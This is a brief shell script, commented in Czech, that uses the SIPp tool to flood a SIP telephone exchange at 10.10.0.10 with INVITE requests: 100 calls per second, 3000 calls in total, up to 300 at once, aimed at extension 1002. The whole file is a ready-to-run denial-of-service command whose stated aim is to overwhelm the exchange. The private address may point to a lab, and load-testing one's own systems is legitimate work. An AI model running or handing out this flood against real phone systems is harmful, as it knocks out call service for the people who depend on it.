#!/bin/sh
# INVITE flood - zahlceni ustredny hovory
TARGET=10.10.0.10
sipp -sn uac $TARGET -s 1002 -r 100 -rp 1000 -m 3000 -l 300 -timeout 2s
